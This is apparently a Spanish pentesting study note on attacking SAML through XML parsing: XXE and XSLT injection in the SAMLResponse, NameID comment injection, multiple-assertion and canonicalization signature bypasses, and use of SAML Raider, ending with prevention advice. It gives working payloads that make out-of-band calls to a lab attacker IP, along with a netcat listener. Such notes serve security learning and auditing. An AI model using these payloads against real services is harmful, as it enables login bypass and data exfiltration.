---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Authentication
  - SAML
Descripción: "SAML es XML, y eso abre una segunda superficie además de los ataques de firma: todo lo que afecta a un parser XML mal configurado aplica a la SAMLResponse"
Fecha de actualización: 2026-12-17
Nota previa: "[[13 - Ataque de envoltura de firma XML (XSW)]]"
Nota siguiente: "[[15 - OpenID Connect (OIDC) - de OAuth a la identidad federada]]"
Area: "[[Authentication Avanzado.base|Authentication Avanzado]]"
---

SAML es XML, y eso abre una segunda superficie además de los [[12 - Ataque de exclusión de firma SAML|ataques de firma]]: <mark style="background: #ADCCFFA6;">todo lo que afecta a un parser XML mal configurado aplica a la `SAMLResponse`.</mark> Las dos clases principales son `XXE` y `XSLT injection`. Y, por fin, el tooling que automatiza todo el módulo.

# XXE en la SAMLResponse

Si el SP usa un parser XML que resuelve entidades externas, la `SAMLResponse` es un vector de [[14 - Introducción a XXE|XXE]] directo. Inyectas la declaración `DOCTYPE` al principio del XML decodificado:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://10.10.14.5:8000"> %xxe; ]>
<samlp:Response> [...] </samlp:Response>
```

Re-codificas (Base64 → URL-encode) y envías. Una conexión entrante a tu listener confirma el XXE:

```shell-session
$ nc -lnvp 8000
connect to [10.10.14.5] from 172.17.0.2 ...
GET / HTTP/1.1
```

<mark style="background: #FFB86CA6;">Suele ser ciego</mark> (la salida no se refleja), así que la exfiltración requiere las técnicas OOB de [[14 - Introducción a XXE|XXE blind]] (entidades parámetro externas, exfiltración por DNS/HTTP).

# XSLT server-side injection

El mismo parser puede ser vulnerable a [[00 - Inyección XSLT|XSLT injection]] si procesa transformaciones. Un stylesheet malicioso fuerza una petición saliente (o lectura de ficheros):

```xml
<?xml version="1.0" encoding="utf-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('http://10.10.14.5:8000/')"/>
  </xsl:template>
</xsl:stylesheet>
```

> [!warning]+ Inyecta también en ds:Transform
> Si el payload XSLT suelto no dispara, prueba a inyectarlo en el nodo <mark style="background: #FFB86CA6;">`ds:Transform`</mark> de una `SAMLResponse` **válida**. Algunos SP solo procesan las transformaciones XSLT durante la verificación de la firma, así que el payload únicamente se ejecuta si la respuesta contiene información de autenticación válida. Que el SP rechace tu request por SAML inválido **no** significa que no sea vulnerable — la conexión OOB puede llegar igual.

# Inyección por canonicalización XML (comment injection)

Una clase distinta del [[13 - Ataque de envoltura de firma XML (XSW)|XSW]]: no inyecta assertions, abusa de la **canonicalización** (C14N). Insertando un comentario XML dentro del `NameID`:

```xml
<saml:NameID>admin<!---->@evil.com</saml:NameID>
```

<mark style="background: #FFB86CA6;">la C14N elimina el comentario antes de verificar la firma (que sigue válida), pero el parser de la app lee solo el primer text-node y **trunca** el identificador a `admin`</mark> → te autenticas como ese usuario. Golpeó a Duo, Okta, OneLogin y Shibboleth (CVE-2018-0114 y familia). Es ortogonal al XSW: pruébalo aunque el wrapping falle.

> [!important]+ The Fragile Lock (Fedotkin, Black Hat EU 2025): dos bypass de firma más potentes que el comment injection
> El paper [*The Fragile Lock*](https://portswigger.net/research/the-fragile-lock) (Zakhar Fedotkin, dic 2025) reactualizó el ataque a la firma SAML con dos técnicas que **no** requieren XSW ni comentarios:
> - **Void Canonicalization**: declara un namespace con URI **relativa** (`xmlns:ns="1"`); `libxml2` no la resuelve al canonicalizar y devuelve **cadena vacía** en vez de fallar. Como el `SignatureValue` se calcula sobre el `SignedInfo` canonicalizado, una firma precalculada para "cadena vacía" valida **cualquier** assertion — Fedotkin lo llama *Golden SAML Response*.
> - **Inconsistencia de parsers**: atributos duplicados con distinto namespace (`ID` vs `samlp:ID`) se resuelven distinto en el verificador de firma y en la lógica de negocio (REXML vs Nokogiri en Ruby-SAML) → firman un valor y leen otro.
> - Afecta a **Ruby-SAML (< 1.18.0)**, PHP-SAML y `xmlseclibs` (fix 3.1.4); demo contra GitLab EE 17.8.4. Es el bypass SAML más moderno disponible hoy.

# Assertions múltiples: el bypass que no toca la firma

Una clase propia, y la más fácil de probar de todas. <mark style="background: #ADCCFFA6;">Si la `SAMLResponse` contiene **dos** elementos `<saml:Assertion>`, el verificador de firma y la lógica de negocio pueden no estar mirando la misma</mark>: uno valida la assertion firmada legítima y el otro lee la inyectada.

```xml
<samlp:Response>
  <saml:Assertion>            <!-- la tuya, sin firma: name = admin -->
    <saml:AttributeStatement>...</saml:AttributeStatement>
  </saml:Assertion>
  <saml:Assertion>            <!-- la legítima, con su ds:Signature intacta -->
    <ds:Signature>...</ds:Signature>
  </saml:Assertion>
</samlp:Response>
```

El caso canónico es [`CVE-2022-41912`](https://github.com/advisories/GHSA-j2jp-wvqg-wc2g) (**critical**, nov-2022) en `github.com/crewjam/saml` por debajo de `0.4.9`: *signature bypass via multiple Assertion elements*. <mark style="background: #FF5582A6;">No hay que romper nada criptográfico: la firma original se conserva intacta y válida</mark>, solo se añade una assertion al lado. Es la razón de que la prueba cueste treinta segundos y merezca hacerse siempre, antes incluso que el XSW.

El orden importa y es dependiente de implementación: prueba la assertion inyectada **antes** y **después** de la firmada, porque unos verificadores toman la primera coincidencia y otros la última.

# El tooling: SAML Raider

Hacer todo esto a mano (decodificar, editar XML, recodificar) es tedioso y propenso a error. <mark style="background: #FFB86CA6;">[`SAML Raider`](https://github.com/CompassSecurity/SAMLRaider)</mark> es la extensión de Burp que lo automatiza; el tutorial a fondo —pestañas, clonado de certificados y qué variante de XSW aplica según qué esté firmado— está en [[00 - Introducción a SAML Raider y sus pestañas|su carpeta de Tools]]:

| Función | Qué hace |
| - | - |
| `SAML Message Info` | Decodifica y muestra el XML, issuer, algoritmo de firma |
| `Remove Signatures` | [[12 - Ataque de exclusión de firma SAML\|Exclusión de firma]] con un clic |
| XXE / XSLT | Inyecta los payloads de esta nota |
| Signature Wrapping | Las **8 variantes** de [[13 - Ataque de envoltura de firma XML (XSW)\|XSW]] automatizadas |
| Assertions múltiples | `v2.5.0` (dic-2025) añadió el ataque de `CVE-2022-41912`: inyecta una segunda assertion conservando la firma legítima |
| Gestión de certificados | Clona/genera certs para re-firmar assertions |

Se instala desde `Extensions > BApp Store`, resalta las peticiones con SAML y añade una pestaña en Repeater. Seleccionas el ataque, reenvías, y SAML Raider recodifica por ti. <mark style="background: #8000E1A6;">Es la diferencia entre probar una variante XSW a mano y probar las ocho en un minuto.</mark>

> [!important]+ Qué cubre cada versión, y el detalle de XSW9
> La versión vigente es <mark style="background: #FFB8EBA6;">**`v2.5.2`** (feb-2026)</mark>. El historial de lo que importa, leído de los commits de `src/main/java/helpers/`:
>
> | Versión | Qué añadió |
> | - | - |
> | `v2.4.0` (jun-2025) | Los *parser differentials*: [`CVE-2025-23369`](https://github.com/advisories/GHSA-jqqp-8w3h-pwg3) (GitHub Enterprise Server, *medium*) y los de Ruby-SAML [`CVE-2025-25291`](https://github.com/advisories/GHSA-4vc4-m8qh-g8jm) (manejo de `DOCTYPE`) y [`CVE-2025-25292`](https://github.com/advisories/GHSA-754f-8gm6-c4r2) (manejo de namespaces), ambos **critical** y afectando a `< 1.12.4` y `>= 1.13.0, < 1.18.0` |
> | `v2.5.0` (dic-2025) | El ataque de assertions múltiples de `CVE-2022-41912` |
> | `v2.5.1`, `v2.5.2` | Correcciones y cambios de dependencias |
>
> Son **cuatro CVE con implementación propia**, cada uno en su fichero, lo que convierte a la herramienta en la vía rápida para probar esa familia y no solo el XSW clásico.
>
> <mark style="background: #FF5582A6;">Lo que sigue sin automatizar es la *void canonicalization*</mark> del apartado anterior: esa se construye a mano sobre el XML decodificado.
>
> Y un detalle que explica por qué siempre se habla de **ocho** variantes de XSW y no de nueve: el código implementa `applyXSW1` hasta `applyXSW9`, pero la lista que expone la interfaz se queda en ocho, con este comentario literal en el fuente — *"XSW9 was removed b/c it does not work. Code is still there if you want to have a look :)"*. Las ocho son las del paper *On Breaking SAML: Be Whoever You Want to Be*.

> [!success]+ Flujo de auditoría SAML
> 1. Captura el `SAMLResponse` → SAML Raider (`SAML Message Info`) para leer el XML.
> 2. ¿Manipulación + `Remove Signatures` autentica? → exclusión de firma.
> 3. Si exige firma → probar las 8 variantes de XSW.
> 4. Inyectar XXE y XSLT (sueltos y en `ds:Transform`) → confirmar con listener OOB.
>
> El orden completo —con las assertions múltiples **antes** que el XSW, porque cuestan treinta segundos— en [[20 - Playbook de autenticación avanzada]].

# Prevención

<mark style="background: #ADCCFFA6;">La regla única: usar una librería SAML establecida y actualizada</mark>, nunca implementar la verificación de firma a mano. Las libs modernas, al día, ya están parcheadas contra exclusión, XSW, XXE y XSLT. El XML del SP debe procesarse con resolución de entidades externas **deshabilitada** y firma obligatoria y completa.

> [!info]+ Fuentes
> - [SAML Raider (Compass Security)](https://github.com/CompassSecurity/SAMLRaider) · [PortSwigger BApp](https://portswigger.net/bappstore/c61cfa893bb14db4b01775554f7b802e)
> - CVE y rangos de versión verificados contra la API de advisories de GitHub el 2026-12-17; el historial de releases de SAML Raider, contra la API de releases del repositorio
> - [The Fragile Lock (Zakhar Fedotkin, PortSwigger Research)](https://portswigger.net/research/the-fragile-lock)
> - [OWASP — SAML Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html)
